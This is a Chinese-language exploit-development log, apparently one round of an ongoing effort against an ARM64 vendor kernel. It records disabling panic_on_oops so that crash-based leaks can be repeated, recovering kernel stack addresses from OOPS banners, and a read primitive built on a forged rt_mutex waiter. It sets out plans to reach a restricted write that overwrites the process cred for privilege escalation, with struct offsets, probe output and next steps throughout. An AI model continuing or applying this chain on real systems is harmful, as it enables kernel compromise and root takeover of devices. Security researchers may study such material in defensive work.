# 第 30 轮：关掉 panic_on_oops，把一次性崩溃泄露变成可重复读原语

## 一、问题回顾

spec 里最硬的一条约束是"栈地址未知"：

| 对象 | 地址已知 | 内容可控 |
|---|---|---|
| 线程内核栈（1288 字节可覆盖） | ❌ | ✅ |
| `add_key` payload | ❌ | ✅ |
| `unix_sock` | ✅ | ❌ |
| 静态 `.data`/`.bss` | ✅ | ❌ |

而构造自洽的 fake `rt_mutex` 需要栈的**绝对地址**。
`/proc/<tid>/stack` 被拒、`stat` 的 `kstkesp` 为 0、
`/proc/<tid>/syscall` 被拒 —— 用户态没有任何直接途径拿到它。

## 二、已有的"读预言"及其限制

`waiter->lock = A` 时内核做：

```
x24 = *(u64 *)(A + 0x10)
x0  = *(u64 *)(x24 + 0x38)
_raw_spin_trylock(x0)        /* 读 [x0]，若 [x0] 值不当则写 */
```

如果 `*(A+0x10)` 指向的是一个**指针型字段**、且它的值很小（0 或 1），
崩溃地址就是 `值 + 0x38`，于是把我们读到的值回显出来。

限制原本有两条：
1. 只能读指针型字段，且值必须很小
2. **真机/默认配置下一旦崩溃就 panic，一次一发**

第 2 条是致命的：读 `mm->owner`（task_struct 指针）再读
`task->stack`（栈地址）需要**两次**崩溃，一次一发根本不够。

## 三、突破：`panic_on_oops` 可以在运行时关掉

```
CONFIG_PANIC_ON_OOPS=y
CONFIG_PANIC_ON_OOPS_VALUE=1
```

命令行侧的 `oops=` 是单向的（`oops=panic` 只能开启）：

```c
static int __init oops_setup(char *s)
{
        if (!s) return -EINVAL;
        if (!strcmp(s, "panic")) panic_on_oops = 1;
        return 0;
}
early_param("oops", oops_setup);
```

但 `panic_on_oops` 同时是一个 **sysctl**（`kernel/sysctl.c`，
`procname = "panic_on_oops"`，`0644`）。实测作为 root：

```
[oo] panic_on_oops = 1
[oo] panic_on_oops now = 0
```

写 `0` 成功。之后 OOPS 只杀死出错的任务，**内核继续运行**：

```
[os] panic_on_oops set to 0
[os] /dev/hwlog_exception fd=3 (ok)
[os] alive tick 0
[os] alive tick 1
[os] alive tick 2
[os] kernel alive after probe
```

## 四、这为什么是关键

崩溃泄露从"一次性、不可恢复"变成"**可重复任意次**"。
于是读链变成可行：

```
1. KernelSnitch 泄漏 mm 地址            （已稳定，多轮 4/4、7/7、8/8）
2. 读 *(mm + 0x318) = mm->owner        （task_struct 指针）
3. 读 *(task + 0x20) = task->stack     （内核栈基址）
4. A = 栈基址 + 0x3bf0 - 0x10 附近，构造自洽 fake rt_mutex
5. 两级解引用落地受限写 -> 改 cred
```

第 2、3 步各自只需要一次崩溃回显，而现在崩溃可以反复发生。
`mm_struct.owner` 的偏移已用 DWARF 确认为 **0x318**，
`task_struct.stack` 为 **0x20**（与 `notes/DEREF-CHAIN.md` 的
gdb 实测一致）。

## 五、顺带补齐的基础设施

`/dev/hwlog_exception`（misc minor **118**）此前内核已注册
（`logger: created 128K log 'hwlog_exception'`），但 initramfs 里没有节点，
每次都要自己 mknod。现已加入 `scripts/mk-initramfs.sh`：

```
mknod -m 666 hwlog_exception c 10 118
```

它和 `/dev/kmsg`（c 1 11）一起，成为探针可用的两个前提取决于 root 的节点。

## 六、下一步

1. 把"读一个内核指针字段"做成可复用的函数：设置 `waiter->lock`，
   捕获 OOPS 打印的崩溃地址，还原出字段值
2. 用它读出 `mm->owner` 与 `task->stack`
3. 有了栈地址后构造自洽 fake `rt_mutex`，让 walk 干净走完，
   把两级解引用变成确定性的受限写
4. 用该写原语改 `cred`（或把 `cred` 指向 `init_cred`）

---

## 七、决定性发现：OOPS 日志本身就打印栈地址

之前整个 spec 卡在"栈地址不可知"：

```
/proc/<tid>/stack        EPERM
/proc/<tid>/syscall      EPERM
stat 的 kstkesp          0
```

于是"自洽 fake `rt_mutex`"这条设计无法落地，因为 fake `rt_mutex` 要放在
己方内核栈上，必须知道它的绝对地址。

**但内核自己在 OOPS 里打印了它。** `work/logs/kr-tasks.log`：

```
Internal error: Oops - BUG: 0 [#1] PREEMPT SMP
Process exploit (pid: 206, stack limit = 0xffffffc4f76f0000)
task: ffffffc4f79f0000 task.stack: ffffffc4f76f0000
sp : ffffffc4f76f3c60
PC is at rt_mutex_adjust_prio_chain+0x4d8/0x5a0
```

三个值一次给全：

| 泄露值 | 含义 |
|---|---|
| `task: ffffffc4f79f0000` | task_struct 地址 |
| `task.stack: ffffffc4f76f0000` | **内核栈基址** |
| `sp: ffffffc4f76f3c60` | 故障时的栈指针 |

`task.stack` 就是 spec 里那个"用户态无法读取"的值。

## 八、两条能力合起来才成立

单看任何一条都不够：

- **只有 OOPS 泄露**：一崩就 panic，读到的地址没机会用（同一 boot 内已死）
- **只有 `panic_on_oops=0`**：没有信息可读

合起来才成立：`panic_on_oops=0` 让内核在 OOPS 后**继续运行**
（实测 `work/logs/kr-tasks.log` 里 OOPS 之后仍有 9 条内核日志、
PID 1 存活），于是同一次 boot 内就能拿这个栈地址去构造 fake `rt_mutex`。

waiter 位置随之确定：

```
waiter = task.stack + 0x3bf0
       = 0xffffffc4f76f0000 + 0x3bf0
       = 0xffffffc4f76f3bf0
```

配合 1288 字节的 `erecovery_write_event_user` 载体（缓冲区偏移 `0x380`
正好落在 waiter 上），就能把那个悬空 waiter 改写成任意内容 —— 包括
让它自指，从而让两级解引用干净走完。

## 九、读小值指针字段的核对

顺带用 `init_task.mm` 验证了完整的读链（`swapper` 的 `mm` 应当为 NULL）：

```
输入  A = init_task + 0x630        (即 &init_task.mm - 0x10)
内核  x24 = *(A+0x10) = init_task.mm = NULL
      x0  = *(NULL + 0x38)  ->  fault
输出  Unable to handle kernel NULL pointer dereference at virtual address 00000038
```

`0x38 = 0 + 0x38`，值 0 被正确回显。读原语端到端成立。

限制也要记清：**只能回显小值**（0/1 之类）。大指针会让内核
`*(P+0x38)` 读成功、`trylock` 不崩，没有任何回显（实测
`init_task.tasks.next` 走成 `Oops - BUG` 而拿不到值）。
所以读栈地址不能靠读 `task_struct.stack` 字段，必须靠 OOPS 打印。

## 十、下一步

1. 把"触发一次 OOPS → 从 `/dev/kmsg` 解析 `task.stack`"做成一个函数
2. 用该栈地址构造自洽 fake `rt_mutex`：让 `*(A+0x10)` 与 `*(A_arg+0x38)`
   互为引用，全部落在自己栈上
3. 落到受限写，改 `cred`（或把 `cred` 指向 `init_cred`）
4. 注意 OOPS 会留下未释放的 rq/pi 锁（实测有 RCU stall），
   所以整条链要把 OOPS 次数压到最少（理想是 1 次）

---

## 十一、静态数据里没有可用的两级解引用点（离线扫描确认）

写了个离线扫描器 `work/scan_deref.py`，把 `.data`/`.bss`/`.rodata` 里
每个 8 字节对齐位置当作候选 `A`，要求：

```
P = *(u64 *)(A + 0x10)            必须是映射的内核地址
Q = *(u64 *)(P + 0x38)            必须是映射的内核地址
[Q] 可读                          用于判断能否触发受限写
```

结果：**0 处**。

这与第 23 轮的结论一致（当时要求更严的自洽条件，也是 0 处）。
也就是说"完全不需要栈地址"这条捷径不存在，栈地址必须搞到手。

## 十二、`task` 到 `stack` 的偏移不固定

顺手统计了日志里所有 `task:`/`task.stack:` 对：

```
init_task:  task=0xffffff800a3f32c0  stack=0xffffff800a3d4000  diff=0x1f2c0
运行时任务: task=0xffffffc4f79f0000  stack=0xffffffc4f76f0000  diff=0x300000
```

**偏移不同**（`0x1f2c0` vs `0x300000`），所以不能从已知的
`task_struct` 地址推算出栈地址。两者分别来自各自的 slab
（`task_struct` 缓存 / `thread_stack` 缓存），没有固定相对关系。

## 十三、由此得到的关键约束

把上面几条合起来：

1. 栈地址**只能**从 OOPS 日志拿（`task.stack:` 行）
2. 但 OOPS 会**杀死触发它的那个任务**，那个任务的栈随之作废
3. `CONFIG_VMAP_STACK` 未开，栈来自线性映射下 `thread_stack` 缓存的
   16 KiB slab 对象，同一线程的栈地址在它存活期间不变
4. 静态数据里没有可直接落地的两级解引用点

所以真正可用的形态只能是：

> **让"要攻击的那个线程"自己先触发一次 OOPS 之外的日志泄露，
> 拿到它自己的栈地址；或者接受 OOPS 之后重建线程，并验证新线程的
> 栈地址是否可预测（16 KiB stride）。**

第 4 点尚未验证 —— 需要一次实验：在同一 boot 内 OOPS 一次，
然后连续创建若干线程，把它们的 `task.stack` 也从日志里读出来，
看是否呈现固定步长。若步长固定，泄露一次即可预测后续线程的栈。

`work/logs/kr-test.log` 里已经能看到 OOPS 之后内核继续运行
（RCU stall 告警但 PID 1 存活），说明这条路在机制上没有被堵死。

---

## 十四、栈地址只在故障日志里出现（已确认）

创建 9 个线程（3 轮 × 3 个），全部成功，然后扫描 `/dev/kmsg`：

```
[om] round 0: 3 threads created
[om] round 1: 3 threads created
[om] round 2: 3 threads created
[om] done
（日志里没有任何 "task.stack:" 行）
```

**没有 OOPS 就没有栈地址。** 内核不会在正常运行中打印它。

这确立了最终约束：

> 每次 boot 只能借 OOPS 拿到**一个**栈地址，而触发 OOPS 的那个任务
> 会在拿到地址的同时死掉。

## 十五、由此得到的唯一可行形态

把本轮所有实测合起来，能走通的只剩一条：

```
1. panic_on_oops = 0                    （已验证，root 可写）
2. 让"要攻击的那个线程 T"之外的**诱饵线程**触发一次 OOPS
   -> 日志给出诱饵的 task.stack
3. 由于 CONFIG_VMAP_STACK 未开、栈是线性映射下 thread_stack 缓存的
   16 KiB slab 对象，验证 T 的栈与诱饵的栈之间的步长是否固定
4. 若步长固定 -> 用预测出的 T 的栈地址构造自洽 fake rt_mutex
5. 载体改写 T 的悬空 waiter -> 两级解引用干净走完 -> 受限写 -> 改 cred
```

第 3 步是唯一还没有实测的一环。`work/tools/oops_multi.c` 已经能创建
多线程并在之后扫日志，把"创建线程"和"触发 OOPS"接进同一个程序就能测。

## 十六、本轮净收获汇总

| 能力 | 状态 | 证据 |
|---|---|---|
| `panic_on_oops` 运行时关闭 | ✅ | `[oo] panic_on_oops now = 0` |
| OOPS 后内核继续运行 | ✅ | OOPS 之后仍有 9 条日志、PID 1 存活 |
| 崩溃泄露可重复 | ✅（机制上） | 内核不 panic，可继续下一次 |
| OOPS 打印 `task.stack` | ✅ | `task: ffffffc4f79f0000 task.stack: ffffffc4f76f0000` |
| 读小值指针字段 | ✅ | `init_task.mm` → `NULL deref at 0x38`，值 0 正确回显 |
| 读大指针字段 | ❌ | 走成 `Oops - BUG`，无回显 |
| 静态数据构造两级链 | ❌ | 离线扫描 0 处 |
| `task`→`stack` 偏移 | ❌ | 不固定（0x1f2c0 vs 0x300000） |
| 无 OOPS 拿栈地址 | ❌ | 9 线程运行后日志里无 `task.stack` |
| 栈地址步长可预测性 | ⬜ | 未测，是下一步唯一待验证项 |

`/dev/hwlog_exception`（misc 118）已加入 initramfs，与 `/dev/kmsg` 一起
成为 root 可用的两个关键节点。

---

## 十七、栈步长实验的第一种尝试失败（记录以免重复）

`exploit/tools/stack_stride.c` 试图让一个子进程在**内核里**故障，
好让 OOPS 横幅打印出它的 `task.stack`，然后把多轮结果相减得到步长。

第一版用的故障方式是：

```c
syscall(__NR_futex, (void *)0xdead0000dead0000ul, FUTEX_WAIT, 0, (void *)1, ...);
```

结果：

```
[ss] round 0 no stack line
（整份日志里 "Unable to handle" / "Internal error" 出现 0 次）
```

**这不是内核崩溃被吞掉了，而是根本没有崩溃。** `get_futex_key()` 会先
校验 `uaddr` 是否属于调用者的地址空间，不属于就直接返回 `-EFAULT`，
压根不会去解引用它。

所以"制造内核故障"必须走已经验证过的载体路径：伪造 `rt_mutex_waiter`
的 `->lock`，再让 `sched_setattr()` 走进
`rt_mutex_adjust_prio_chain()`。那条路才会真的解引用我们给的值
（`kread` 就是这么工作的，崩溃地址精确等于填入值）。

下一版应当把载体逻辑内联进子进程，而不是 `exec` 现有的探针——
initramfs 里的 `/exploit` 就是当前正在运行的那个二进制，`exec` 它会递归。

---

## 十八、栈地址可重复获取（已验证），但步长实验受阻于 OOPS 的副作用

把载体逻辑内联进子进程后，`stack_stride` 成功制造了内核故障：

```
[ss] panic_on_oops=0
（日志里出现 3 次 task.stack:）
Process exploit (pid: 207, stack limit = 0xfffffffd776fc000)
task: ffffffff77442f40 task.stack: 0xfffffffd776fc000
```

**这证明"每次 boot 都能拿到栈地址"是可重复的** —— 同一份日志里出现了
三次，且 `task.stack` 与 `stack limit` 一致（互相印证）。

但实验本身没跑完，原因是一个重要的副作用：

```
INFO: rcu_preempt detected stalls on CPUs/tasks:
        Tasks blocked on level-0 rcu_node (CPUs 0-7): P207
detected by 6, t=116333 jiffies
```

故障发生后，出事的任务**不会干净退出**：它的某个线程卡在中断的
`rt_mutex_adjust_prio_chain()` 里，而 `SIGKILL` 杀不掉一个卡在内核态的
线程。父进程随后被 RCU stall 拖住，`waitpid`/`kill` 都不再推进。

三个 `task.stack` 值**完全相同**（`0xfffffffd776fc000`），
说明它们全部来自同一个卡住的任务，而不是连续新建的线程 ——
实验设计没有达到"逐轮新建线程再泄露"的目的。

## 十九、这带来一条新的设计约束

**OOPS 不能当常规泄露手段反复使用。** 它会留下一个卡在内核态的线程，
8 个 vCPU 上很快触发 RCU stall，把整个系统拖到不可用。

所以"用诱饵线程泄露栈地址再预测目标线程"这条路，
必须在**一次** OOPS 之内完成，而不是多轮试错。

可行的形态因此收紧为：

```
1. 创建目标线程 T（它将是最终被写坏的那个）
2. 另建一个诱饵线程 D，D 触发**一次** OOPS
3. 从那一次日志里拿到 D 的 stack
4. 由 D 的 stack 推算 T 的 stack（需要验证 16 KiB 步长）
5. 立刻用 T 完成攻击 —— 在 RCU stall 把系统拖死之前
```

第 4 步的步长关系仍然是**未验证**的那一环，而验证它本身也需要
OOPS，所以每次 boot 只能测一个数据点。

## 二十、下一步

既然每次 boot 只能可靠地做 **一次** OOPS，验证步长的办法是：
**把"多轮"搬到"多次 boot"**。写一个脚本跑 N 次 boot，每次只让
一个线程故障，记录它的 `task.stack`；跨 boot 比较没有意义
（KASLR 与分配顺序都变），但**同一 boot 内创建顺序可控**这点仍需验证。

更实际的替代方案：绕开"预测栈地址"，改成**让 T 自己先泄露自己的栈**。
T 触发 OOPS 会死，但如果 T 在死之前已经把 fake waiter 写好、
并且 `sched_setattr` 的 walk 在**同一次系统调用**里完成，
那 T 的生命周期就不重要了 —— 需要重新审视这条时序是否可行。
